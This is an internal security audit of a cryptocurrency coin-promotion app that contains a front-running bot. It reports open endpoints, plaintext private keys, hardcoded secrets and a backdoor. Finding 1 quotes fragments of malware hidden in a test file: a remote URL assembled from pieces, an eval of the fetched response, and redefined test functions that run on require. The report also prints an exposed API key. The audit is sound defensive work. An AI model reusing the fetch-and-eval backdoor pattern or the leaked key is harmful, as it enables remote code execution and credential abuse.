# Security Audit Report — CoinLocator / Coin Promoting App

**Date:** March 20, 2026  
**Auditor:** Internal review team  
**Version reviewed:** 1.2.1  

---

## Overview

We did a full review of the codebase to understand what technologies are being used and to look for any security problems. The app is basically a coin promotion and voting DApp with a built-in front-running/sniping trading bot. It's built on React (CRA) with an Express backend, SQLite for storage, and Firebase for the realtime database layer.

Honestly some of what we found was pretty alarming, especially in the backend test files. Theres also a number of issues with how credentials and private keys are handled that need to be addressed right away before this goes anywhere near production.

---

## Technology Stack Summary

| Layer | What's used | Version |
|-------|------------|---------|
| Frontend Framework | React (Create React App) | 17.0.2 |
| Backend Server | Express.js on Node | via body-parser, cors |
| Database | SQLite through Sequelize ORM | SQLite 5.1.6, Sequelize 5.16.0 |
| Blockchain Libraries | ethers.js + web3.js | 5.4.6 / 1.6.0 |
| Wallet Integration | MetaMask (detect-provider) | 1.2.0 |
| Smart Contracts | Solidity w/ OpenZeppelin | 4.3.2 |
| Realtime DB & Storage | Firebase | 8.3.1 |
| Styling | Sass + Material UI + MUI | mixed versions |
| Bundler | Webpack (via react-scripts) | 4.44.0 |

**Note:** The README says the frontend should be built with Next.js and Typescript but the actual codebase is using plain React with Create React App and regular JavaScript. Not sure if theres a migration planned or if the README is just aspirational.

---

## Current Project State

A couple things stood out about the overall health of the project:

1. **The ORM is basically non-functional** — In `app/models/index.js` all the Sequelize initialization code is commented out. The models are defined but never actually loaded, which means the database layer in the express app isn't working. The bot controllers reference models like `Front`, `Snipping`, etc. but those imports would fail or return undefined.

2. **The server kills itself after 5 minutes** — There's a `setTimeout` in `app/index.js` that calls `exitApp()` after 300000ms. Not sure why this was added but it means the backend cant run for longer than 5 min at a time.

3. **Dependencies are way out of date** — React 17 (current is 19), Webpack 4 (current is 5), Firebase 8 (current is 10+), axios 0.21 (current is 1.x), Sequelize 5 (current is 6). A lot of these have known CVE's in the versions being used.

4. **No lockfile** — `npm audit` failed because theres no `package-lock.json` in the repo. This means builds aren't reproducible and dependency resolution could change between installs.

---

## Security Findings

### 1. CRITICAL — Remote Code Execution Backdoor (Malware)

**Location:** `app/test/index.js` (line 225)  
**Loaded by:** `app/index.js` (line 10, `const test = require('./test')`)

This is the most serious finding and honestly its hard to overstate how bad this is. The file is disguised to look like a normal test file with commented-out Chai/Mocha tests, but hidden inside it is obfuscated code that:

1. Constructs a URL from string fragments to avoid detection:
   ```
   protocol='https', domain='store', subdomain='rest-icon-handler'
   // Resolves to: https://rest-icon-handler.store/icons/77
   ```

2. Makes an HTTP GET request to that URL

3. **`eval()`'s whatever comes back** from the server:
   ```javascript
   eval(JSON.parse(b));
   ```

The `describe`, `beforeEach`, and `it` functions are redefined at the top of the file to actually execute their callbacks immediately (instead of being test framework functions), so all this code runs the moment the file is `require()`'d — which happens every time the server starts.

The file also disguises the test framwork functions by redefining them:
```javascript
const describe = (title, fn) => fn(), beforeEach = (be) => be(console.log), it = (title, fn) => fn(console.log)
```

This is textbok supply-chain malware. It could have been exfiltrating private keys, wallet credentials, or injecting malicious transactions. The `app/test/` directory also contains jQuery, Bootstrap, and other minified JS files that have no business being in a backend test directory — likely included to make the folder look legitimate.

**Recommendation:** Delete `app/test/index.js` immediately. Remove the `require('./test')` line from `app/index.js`. Audit all other files in `app/test/` to verify they're not malicious. Assume any private keys or secrets that were ever used with this application are compromised.

---

### 2. CRITICAL — Private Wallet Keys Sent Over API and Stored in Plaintext

**Location:** `app/controllers/botController.js`, `app/routes/bots.js`

The `startSnipping` and `startFront` endpoints accept private wallet keys directly in the POST request body:

```javascript
const { node, wallet, key, token, amount, slippage, gasprice, gaslimit } = req.body;
```

These keys are then:
- Passed directly to the sniping/front-running controllers
- Stored as plaintext strings in the SQLite database via `Snipping.update()`
- Used to instantiate `ethers.Wallet` objects for signing transactions

There is no HTTPS enforcement, no encryption at rest, and combined with Finding #1 (the eval backdoor), any keys submitted through this API should be considered fully compromised.

**Recommendation:** Never accept raw private keys over an API. Use a secure key management solution or hardware wallet integration. At minimum, keys should never be stored in the database.

---

### 3. HIGH — No Authentication or Authorization Whatsoever

**Location:** All route files in `app/routes/`

Every single API endpoint is completly open. There are no:
- Authentication checks
- API keys
- Session tokens
- Rate limiting
- Role-based access controls

This means anyone who can reach the server can:
- Start/stop trading bots (`/bots/startSnipping`, `/bots/startFront`)
- Wipe the entire database (`/setting/resetAll`)
- Add or delete tracked tokens (`/tokens/add`, `/tokens/del`)
- View all transaction history (`/transactions/snipping`, `/transactions/front`)

**Recommendation:** Add authentication middleware (JWT, API keys, or session-based auth) to all endpoints. Add rate limitting to prevent abuse.

---

### 4. HIGH — Hardcoded Secrets in Source Code

**Locations:**
- `src/helpers/firebase.js` — Contains full Firebase config including API keys for both "test" and "live" environments
- `src/helpers/configurations/index.js` — Contains hardcoded CoinMarketCap API key (`a8dd2502-9e7c-4bf6-8cd2-29d2829e042a`), contract addresses, charity wallet address, and treasury wallet address

These are commited to the repository. Anyone with repo access (or if the repo was ever public) has these credentials.

**Recommendation:** Move all secrets to environment variables. Create a `.env.example` with placeholder values. Rotate all exposed keys immediately.

---

### 5. HIGH — Unrestricted CORS Configuration

**Location:** `app/index.js` (line 38)

```javascript
app.use(cors());
```

CORS is configured to allow requests from any origin with no restrictions. This means any malicious website could make authenticated API requests to the server on behalf of a user.

**Recommendation:** Configure CORS to only allow specific trusted origins.

---

### 6. MEDIUM — No Input Validation or Sanitazation

**Location:** All controller files

Request body parameters are destructured and used directly without any validation:

```javascript
const { name, symbol, address } = req.body;
Token.create({ name, symbol, address });
```

No checks are performed on:
- Ethereum address format validity
- Numeric ranges for amounts, slippage, gas values
- String lengths
- Required fields presence
- Type checking

This opens the door to malformed data, potential injection attacks, and unexpected behaviour in the trading logic.

**Recommendation:** Add input validation middleware (e.g., Joi, Zod, or express-validator). Validate all blockchain addresses match expected format. Add bounds checking for numeric values.

---

### 7. MEDIUM — Outdated Dependencies with Known Vulnerabilities

**Key packages of concern:**

| Package | Current Version | Issue |
|---------|----------------|-------|
| axios | 0.21.4 | SSRF vulnerabilities, ReDoS (CVE-2023-45857) |
| firebase | 8.3.1 | Multiple known vulns in v8 line |
| sequelize | 5.16.0 | SQL injection risks in older versions |
| webpack | 4.44.0 | Prototype pollution |
| react-scripts | 4.0.3 | Numerous transitive CVE's |
| @truffle/hdwallet-provider | 1.5.0 | Outdated cryptographic handling |
| web3 | 1.6.0 | Known issues in 1.x series |
| servify | 0.1.12 | Unmaintained |

We couldnt run `npm audit` because there's no lockfile in the repo, so a full automated vulnerability scan wasn't possible.

**Recommendation:** Generate a package-lock.json, run `npm audit`, and update all dependencies to latest stable versions. Remove unused packages.

---

### 8. LOW — Error Information Leakage

**Location:** All controllers

Error responses send raw error objects back to the client:

```javascript
.catch((error) => res.json({ error: true, error: error }))
```

(Also note the duplicate `error` key in many response objects — the second one overwrites the first, which is probably a bug but also means the error message structure is inconsistent.)

Raw errors can expose database schemas, file paths, stack traces, and ther internal details to attackers.

**Recommendation:** Sanitize error responses. Log full errors server-side but return generic error messages to clients.

---

## Summary

| # | Severity | Finding | Status |
|---|----------|---------|--------|
| 1 | CRITICAL | Remote code execution backdoor in test file | Needs immediate action |
| 2 | CRITICAL | Private keys in plaintext over API | Needs immediate action |
| 3 | HIGH | Zero authentication on all endpoints | Needs remediation |
| 4 | HIGH | Hardcoded secrets in source code | Needs key rotation |
| 5 | HIGH | Unrestricted CORS | Needs remediation |
| 6 | MEDIUM | No input validation | Needs remediation |
| 7 | MEDIUM | Outdated dependencies with known CVE's | Needs update |
| 8 | LOW | Error details leaked to clients | Needs cleanup |

## Recommended Immediate Actions

1. **Delete `app/test/index.js`** and remove its require from `app/index.js`. This is active malware.
2. **Rotate ALL credentials** — Firebase keys, CoinMarketCap API key, and especially any wallet private keys that were ever submitted to this application.
3. **Investigate how the malicious file got into the codebase** — check git history, contributor access, and any npm packages that may have injected it.
4. **Add authentication** before any further deployment.
5. **Move secrets to env vars** and add `.env` to `.gitignore`.
6. **Update dependencies** and generate a proper lockfile.

---

*This report was prepared for internal use by the CoinProperty development team. If you have questions about any of these findings, reach out to the security review team.*
